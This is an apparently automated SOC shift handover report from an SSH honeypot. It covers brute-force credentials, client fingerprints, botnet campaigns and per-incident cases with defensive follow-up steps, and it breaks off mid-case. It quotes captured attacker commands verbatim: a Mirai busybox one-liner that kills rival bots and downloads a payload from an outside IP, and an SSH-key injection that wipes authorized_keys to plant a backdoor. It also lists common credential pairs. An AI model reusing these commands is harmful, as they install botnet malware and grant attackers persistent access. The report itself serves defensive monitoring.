# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-31 |
| **Generated At** | 2026-12-31T19:17:03Z |
| **Shift Time** | 19:17 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **517** |
| Confirmed Threats | **460** |
| False Positives Filtered | **57** (11.0%) |
| Unique Attacker IPs | **382** |
| Countries of Origin | **61** |
| High Severity Cases | **351** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **166** |
| Malware Samples Analyzed | **9** HIGH · **24** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **4751** |
| Unique Credential Pairs | **2028** |
| Unique Usernames | **555** |
| Unique Passwords | **1490** |
| Successful Auth Pairs | **4687** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 1762 |
| `admin` | 184 |
| `ubuntu` | 134 |
| `user` | 84 |
| `deploy` | 69 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 250 |
| `123` | 133 |
| `1234` | 104 |
| `12345678` | 62 |
| `root` | 61 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `admin` | `vivo12345` | 21 |
| `admin` | `Admin@1234` | 14 |
| `root` | `admin` | 13 |
| `admin` | `admin` | 12 |
| `root` | `root` | 9 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `root` | `He@123456` | `10.0.0.73` | 2026-12-31T02:58:11 |
| `345gs5662d34` | `345gs5662d34` | `10.0.0.73` | 2026-12-31T02:58:15 |
| `root` | `3245gs5662d34` | `10.0.0.73` | 2026-12-31T02:58:17 |
| `dennis` | `dennis123` | `66.116.253.148` | 2026-12-31T02:59:39 |
| `dennis` | `PwfOOZbUyMbZ` | `66.116.253.148` | 2026-12-31T02:59:40 |
| `admin` | `vivo12345` | `138.226.239.234` | 2026-12-31T03:03:20 |
| `try2` | `try2` | `10.0.0.73` | 2026-12-31T03:05:38 |
| `try2` | `L3TAnvvcJPXH` | `10.0.0.73` | 2026-12-31T03:05:40 |
| `root` | `z1x2c3v4b5` | `103.187.165.26` | 2026-12-31T03:06:11 |
| `root` | `ZQn9A7CDf4Hg` | `103.187.165.26` | 2026-12-31T03:06:13 |
| `admin` | `vivo12345` | `10.0.0.73` | 2026-12-31T03:06:59 |
| `admin` | `Admin@1234` | `138.226.239.234` | 2026-12-31T03:07:25 |
| `admin` | `admin` | `35.210.178.114` | 2026-12-31T03:07:37 |
| `test` | `test` | `138.226.239.234` | 2026-12-31T03:07:48 |
| `operator` | `operator` | `10.0.0.73` | 2026-12-31T03:09:50 |
| `admin` | `Admin@1234` | `10.0.0.73` | 2026-12-31T03:14:12 |
| `support` | `admin9999` | `10.0.0.73` | 2026-12-31T03:15:34 |
| `root` | `idc@2027` | `115.159.194.203` | 2026-12-31T03:16:43 |
| `root` | `MoIZIeyoZhWo` | `115.159.194.203` | 2026-12-31T03:16:45 |
| `admin` | `admin` | `138.226.239.233` | 2026-12-31T03:16:49 |
_… 4667 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **517** |
| Sessions with Fingerprint | **34** |
| Unique HASSH Fingerprints | **34** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| OpenSSH | 244 |
| Go SSH scanner | 130 |
| libssh | 6 |
| Unknown | 4 |
| Nmap scanner | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `f02b0c462905...` | libssh-based | 202 | 193 |
| `2ec37a7cc8da...` | Mirai/variant | 78 | 3 |
| `f10d721e02a0...` | Modern SSH client | 16 | 16 |
| `7d01d047ace6...` | Mirai/variant | 14 | 2 |
| `084386fa7ae5...` | Mirai/variant | 7 | 6 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `f02b0c462905...` | OpenSSH | 202 | 193 | libssh-based |
| `2ec37a7cc8da...` | Go SSH scanner | 78 | 3 | Mirai/variant |
| `95420f9d932d...` | OpenSSH | 16 | 15 | — |
| `f10d721e02a0...` | OpenSSH | 16 | 16 | Modern SSH client |
| `7d01d047ace6...` | Go SSH scanner | 14 | 2 | Mirai/variant |
| `084386fa7ae5...` | Go SSH scanner | 7 | 6 | Mirai/variant |
| `0a07365cc01f...` | Go SSH scanner | 7 | 3 | Generic scanner |
| `16443846184e...` | Go SSH scanner | 7 | 7 | Generic scanner |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **92** |
| Campaign Clusters | **3** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1105, T1083, T1140, T1489` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1082, T1592, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 2 | 2 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
sh
```
```
enable
```
```
system
```
```
shell
```
```
busybox sh -c 'for p in mirai sora mozi hajime tsunami gafgyt yakuza owari josho ECCHI; do   killall -9 $p 2>/dev/null; done; for d in /tmp /var/run /dev/shm /var/tmp; do   ls $d 2>/dev/null | while read f; do     [ -x "$d/$f" ] && rm -f "$d/$f" 2>/dev/null;   done; done; cd /tmp || cd /var/run || cd /dev/shm || cd /; wget -q -O su9wyp.sh http://168.220.248.106:9087/payload/a6i3khk75wgf/su9wyp.sh 2>/dev/null || curl -s -o su9wyp.sh http://168.220.248.106:9087/payload/a6i3khk75wgf/su9wyp.sh 2>/dev/null; chmo
```
Source IPs: `47.93.40.73`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
sh
```
```
shell
```
```
enable
```
```
system
```
```
ping; sh
```
Source IPs: `85.130.237.235`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `180.167.207.234`, `8.210.104.151`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **382** |
| Unique ASNs | **138** |
| High-Risk ASNs | **104** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 67 | HIGH |
| `AS45102` | Alibaba (US) Technology Co., Ltd. | 51 | HIGH |
| `AS14061` | DigitalOcean, LLC | 20 | HIGH |
| `AS63949` | Akamai Connected Cloud | 16 | HIGH |
| `AS37963` | Hangzhou Alibaba Advertising Co.,Ltd. | 13 | HIGH |
| `AS398324` | Censys, Inc. | 9 | HIGH |
| `AS31898` | Oracle Corporation | 8 | HIGH |
| `AS15169` | Google LLC | 8 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (332)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-908e45c609a6

| Field | Detail |
|---|---|
| **Source IP** | `66.116.253[.]148` |
| **First Seen** | 2026-12-31 02:59 |
| **Last Seen** | 2026-12-31 02:59 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 02:59:37` | `cowrie.session.connect` |
| `2026-12-31 02:59:37` | `cowrie.client.version` |
| `2026-12-31 02:59:38` | `cowrie.client.kex` |
| `2026-12-31 02:59:39` | `cowrie.login.success` |
| `2026-12-31 02:59:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `66.116.253[.]148` to AbuseIPDB if not already reported
- [ ] Block `66.116.253[.]148` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-6a611b022223

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-12-31 03:03 |
| **Last Seen** | 2026-12-31 03:03 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:03:19` | `cowrie.session.connect` |
| `2026-12-31 03:03:19` | `cowrie.client.version` |
| `2026-12-31 03:03:19` | `cowrie.client.kex` |
| `2026-12-31 03:03:20` | `cowrie.login.success` |
| `2026-12-31 03:03:20` | `cowrie.direct-tcpip.request` |
| `2026-12-31 03:03:20` | `cowrie.direct-tcpip.ja4` |
| `2026-12-31 03:03:20` | `cowrie.direct-tcpip.data` |
| `2026-12-31 03:03:20` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-16664eba9d29

| Field | Detail |
|---|---|
| **Source IP** | `103.187.165[.]26` |
| **First Seen** | 2026-12-31 03:06 |
| **Last Seen** | 2026-12-31 03:06 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:06:09` | `cowrie.session.connect` |
| `2026-12-31 03:06:09` | `cowrie.client.version` |
| `2026-12-31 03:06:10` | `cowrie.client.kex` |
| `2026-12-31 03:06:11` | `cowrie.login.success` |
| `2026-12-31 03:06:13` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.187.165[.]26` to AbuseIPDB if not already reported
- [ ] Block `103.187.165[.]26` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b815bbadabcd

| Field | Detail |
|---|---|
| **Source IP** | `35.210.178[.]114` |
| **First Seen** | 2026-12-31 03:07 |
| **Last Seen** | 2026-12-31 03:07 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:07:32` | `cowrie.session.connect` |
| `2026-12-31 03:07:32` | `cowrie.client.version` |
| `2026-12-31 03:07:32` | `cowrie.client.kex` |
| `2026-12-31 03:07:37` | `cowrie.login.success` |
| `2026-12-31 03:07:37` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.178[.]114` to AbuseIPDB if not already reported
- [ ] Block `35.210.178[.]114` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cf088ac9f9ac

| Field | Detail |
|---|---|
| **Source IP** | `115.159.194[.]203` |
| **First Seen** | 2026-12-31 03:16 |
| **Last Seen** | 2026-12-31 03:21 |
| **Session Duration** | 302s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:16:41` | `cowrie.session.connect` |
| `2026-12-31 03:16:41` | `cowrie.client.version` |
| `2026-12-31 03:16:42` | `cowrie.client.kex` |
| `2026-12-31 03:16:43` | `cowrie.login.success` |
| `2026-12-31 03:21:43` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `115.159.194[.]203` to AbuseIPDB if not already reported
- [ ] Block `115.159.194[.]203` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-43c5c715ca30

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-31 03:16 |
| **Last Seen** | 2026-12-31 03:16 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:16:48` | `cowrie.session.connect` |
| `2026-12-31 03:16:49` | `cowrie.client.version` |
| `2026-12-31 03:16:49` | `cowrie.client.kex` |
| `2026-12-31 03:16:49` | `cowrie.login.success` |
| `2026-12-31 03:16:49` | `cowrie.direct-tcpip.request` |
| `2026-12-31 03:16:50` | `cowrie.direct-tcpip.ja4` |
| `2026-12-31 03:16:50` | `cowrie.direct-tcpip.data` |
| `2026-12-31 03:16:50` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-72f5c87f4e9f

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:18 |
| **Last Seen** | 2026-12-31 03:18 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_3a1e29f7b5aeec9597931712a2ef92ae_small_control'"'"' '"'"'check_3a1e29f7b5aeec9597931712a2ef92ae'"'"'', printf '\n%s|%s\n' 'check_3a1e29f7b5aeec9597931712a2ef92ae_small_control' 'check_3a1e29f7b5aeec9597931712a2ef92ae', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_3a1e29f7b5aeec9597931712a2ef92ae_small_math'"'"' "$((921*834+38))"', (921*834+38, printf '\n%s|%s\n' 'check_3a1e29f7b5aeec9597931712a2ef92ae_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:18:36` | `cowrie.session.connect` |
| `2026-12-31 03:18:36` | `cowrie.client.version` |
| `2026-12-31 03:18:36` | `cowrie.client.kex` |
| `2026-12-31 03:18:38` | `cowrie.login.success` |
| `2026-12-31 03:18:40` | `cowrie.client.size` |
| `2026-12-31 03:18:40` | `cowrie.session.params` |
| `2026-12-31 03:18:40` | `cowrie.command.input` |
| `2026-12-31 03:18:40` | `cowrie.command.input` |
| `2026-12-31 03:18:40` | `cowrie.command.input` |
| `2026-12-31 03:18:40` | `cowrie.command.input` |
| `2026-12-31 03:18:40` | `cowrie.command.input` |
| `2026-12-31 03:18:41` | `cowrie.command.input` |
| `2026-12-31 03:18:41` | `cowrie.command.input` |
| `2026-12-31 03:18:41` | `cowrie.command.input` |
| `2026-12-31 03:18:41` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9ae26312ff83

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:20 |
| **Last Seen** | 2026-12-31 03:20 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f0515ef015adbf7d85c6462e4e8353b7_small_control'"'"' '"'"'check_f0515ef015adbf7d85c6462e4e8353b7'"'"'', printf '\n%s|%s\n' 'check_f0515ef015adbf7d85c6462e4e8353b7_small_control' 'check_f0515ef015adbf7d85c6462e4e8353b7', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f0515ef015adbf7d85c6462e4e8353b7_small_math'"'"' "$((705*521+24))"', (705*521+24, printf '\n%s|%s\n' 'check_f0515ef015adbf7d85c6462e4e8353b7_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:20:07` | `cowrie.session.connect` |
| `2026-12-31 03:20:08` | `cowrie.client.version` |
| `2026-12-31 03:20:08` | `cowrie.client.kex` |
| `2026-12-31 03:20:10` | `cowrie.login.success` |
| `2026-12-31 03:20:11` | `cowrie.client.size` |
| `2026-12-31 03:20:12` | `cowrie.session.params` |
| `2026-12-31 03:20:12` | `cowrie.command.input` |
| `2026-12-31 03:20:12` | `cowrie.command.input` |
| `2026-12-31 03:20:12` | `cowrie.command.input` |
| `2026-12-31 03:20:12` | `cowrie.command.input` |
| `2026-12-31 03:20:12` | `cowrie.command.input` |
| `2026-12-31 03:20:12` | `cowrie.command.input` |
| `2026-12-31 03:20:12` | `cowrie.command.input` |
| `2026-12-31 03:20:12` | `cowrie.command.input` |
| `2026-12-31 03:20:12` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b16682c76c02

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:21 |
| **Last Seen** | 2026-12-31 03:21 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_73c55038d63e3f8d09ce096d17f7203f_small_control'"'"' '"'"'check_73c55038d63e3f8d09ce096d17f7203f'"'"'', printf '\n%s|%s\n' 'check_73c55038d63e3f8d09ce096d17f7203f_small_control' 'check_73c55038d63e3f8d09ce096d17f7203f', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_73c55038d63e3f8d09ce096d17f7203f_small_math'"'"' "$((725*717+53))"', (725*717+53, printf '\n%s|%s\n' 'check_73c55038d63e3f8d09ce096d17f7203f_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:21:39` | `cowrie.session.connect` |
| `2026-12-31 03:21:39` | `cowrie.client.version` |
| `2026-12-31 03:21:39` | `cowrie.client.kex` |
| `2026-12-31 03:21:41` | `cowrie.login.success` |
| `2026-12-31 03:21:43` | `cowrie.client.size` |
| `2026-12-31 03:21:43` | `cowrie.session.params` |
| `2026-12-31 03:21:44` | `cowrie.command.input` |
| `2026-12-31 03:21:44` | `cowrie.command.input` |
| `2026-12-31 03:21:44` | `cowrie.command.input` |
| `2026-12-31 03:21:44` | `cowrie.command.input` |
| `2026-12-31 03:21:44` | `cowrie.command.input` |
| `2026-12-31 03:21:44` | `cowrie.command.input` |
| `2026-12-31 03:21:44` | `cowrie.command.input` |
| `2026-12-31 03:21:44` | `cowrie.command.input` |
| `2026-12-31 03:21:44` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-c88156dafd43

| Field | Detail |
|---|---|
| **Source IP** | `47.236.1[.]169` |
| **First Seen** | 2026-12-31 03:22 |
| **Last Seen** | 2026-12-31 03:22 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:22:07` | `cowrie.session.connect` |
| `2026-12-31 03:22:07` | `cowrie.client.version` |
| `2026-12-31 03:22:07` | `cowrie.client.kex` |
| `2026-12-31 03:22:08` | `cowrie.login.success` |
| `2026-12-31 03:22:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.236.1[.]169` to AbuseIPDB if not already reported
- [ ] Block `47.236.1[.]169` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a37db4e48ff7

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:23 |
| **Last Seen** | 2026-12-31 03:23 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_a4c861fef94778794d727c79313b2ffd_small_control'"'"' '"'"'check_a4c861fef94778794d727c79313b2ffd'"'"'', printf '\n%s|%s\n' 'check_a4c861fef94778794d727c79313b2ffd_small_control' 'check_a4c861fef94778794d727c79313b2ffd', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_a4c861fef94778794d727c79313b2ffd_small_math'"'"' "$((311*312+87))"', (311*312+87, printf '\n%s|%s\n' 'check_a4c861fef94778794d727c79313b2ffd_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:23:15` | `cowrie.session.connect` |
| `2026-12-31 03:23:15` | `cowrie.client.version` |
| `2026-12-31 03:23:15` | `cowrie.client.kex` |
| `2026-12-31 03:23:17` | `cowrie.login.success` |
| `2026-12-31 03:23:19` | `cowrie.client.size` |
| `2026-12-31 03:23:19` | `cowrie.session.params` |
| `2026-12-31 03:23:20` | `cowrie.command.input` |
| `2026-12-31 03:23:20` | `cowrie.command.input` |
| `2026-12-31 03:23:20` | `cowrie.command.input` |
| `2026-12-31 03:23:20` | `cowrie.command.input` |
| `2026-12-31 03:23:20` | `cowrie.command.input` |
| `2026-12-31 03:23:20` | `cowrie.command.input` |
| `2026-12-31 03:23:20` | `cowrie.command.input` |
| `2026-12-31 03:23:20` | `cowrie.command.input` |
| `2026-12-31 03:23:20` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8b1c84cb4aaa

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:24 |
| **Last Seen** | 2026-12-31 03:24 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_783d7502a2469d55f89d6afa64a09c0f_small_control'"'"' '"'"'check_783d7502a2469d55f89d6afa64a09c0f'"'"'', printf '\n%s|%s\n' 'check_783d7502a2469d55f89d6afa64a09c0f_small_control' 'check_783d7502a2469d55f89d6afa64a09c0f', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_783d7502a2469d55f89d6afa64a09c0f_small_math'"'"' "$((872*225+33))"', (872*225+33, printf '\n%s|%s\n' 'check_783d7502a2469d55f89d6afa64a09c0f_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:24:45` | `cowrie.session.connect` |
| `2026-12-31 03:24:45` | `cowrie.client.version` |
| `2026-12-31 03:24:45` | `cowrie.client.kex` |
| `2026-12-31 03:24:47` | `cowrie.login.success` |
| `2026-12-31 03:24:49` | `cowrie.client.size` |
| `2026-12-31 03:24:49` | `cowrie.session.params` |
| `2026-12-31 03:24:50` | `cowrie.command.input` |
| `2026-12-31 03:24:50` | `cowrie.command.input` |
| `2026-12-31 03:24:50` | `cowrie.command.input` |
| `2026-12-31 03:24:50` | `cowrie.command.input` |
| `2026-12-31 03:24:50` | `cowrie.command.input` |
| `2026-12-31 03:24:50` | `cowrie.command.input` |
| `2026-12-31 03:24:50` | `cowrie.command.input` |
| `2026-12-31 03:24:50` | `cowrie.command.input` |
| `2026-12-31 03:24:50` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2b2d58b1c056

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:26 |
| **Last Seen** | 2026-12-31 03:26 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_74532f699e44aa8c43e93c0a5d181486_small_control'"'"' '"'"'check_74532f699e44aa8c43e93c0a5d181486'"'"'', printf '\n%s|%s\n' 'check_74532f699e44aa8c43e93c0a5d181486_small_control' 'check_74532f699e44aa8c43e93c0a5d181486', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_74532f699e44aa8c43e93c0a5d181486_small_math'"'"' "$((867*246+1))"', (867*246+1, printf '\n%s|%s\n' 'check_74532f699e44aa8c43e93c0a5d181486_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:26:11` | `cowrie.session.connect` |
| `2026-12-31 03:26:12` | `cowrie.client.version` |
| `2026-12-31 03:26:12` | `cowrie.client.kex` |
| `2026-12-31 03:26:14` | `cowrie.login.success` |
| `2026-12-31 03:26:15` | `cowrie.client.size` |
| `2026-12-31 03:26:16` | `cowrie.session.params` |
| `2026-12-31 03:26:16` | `cowrie.command.input` |
| `2026-12-31 03:26:16` | `cowrie.command.input` |
| `2026-12-31 03:26:16` | `cowrie.command.input` |
| `2026-12-31 03:26:16` | `cowrie.command.input` |
| `2026-12-31 03:26:16` | `cowrie.command.input` |
| `2026-12-31 03:26:16` | `cowrie.command.input` |
| `2026-12-31 03:26:16` | `cowrie.command.input` |
| `2026-12-31 03:26:16` | `cowrie.command.input` |
| `2026-12-31 03:26:16` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-892e0019126c

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:27 |
| **Last Seen** | 2026-12-31 03:27 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_7b326ad4580ffdf8157411ab7d222d8f_small_control'"'"' '"'"'check_7b326ad4580ffdf8157411ab7d222d8f'"'"'', printf '\n%s|%s\n' 'check_7b326ad4580ffdf8157411ab7d222d8f_small_control' 'check_7b326ad4580ffdf8157411ab7d222d8f', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_7b326ad4580ffdf8157411ab7d222d8f_small_math'"'"' "$((632*592+14))"', (632*592+14, printf '\n%s|%s\n' 'check_7b326ad4580ffdf8157411ab7d222d8f_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:27:35` | `cowrie.session.connect` |
| `2026-12-31 03:27:36` | `cowrie.client.version` |
| `2026-12-31 03:27:36` | `cowrie.client.kex` |
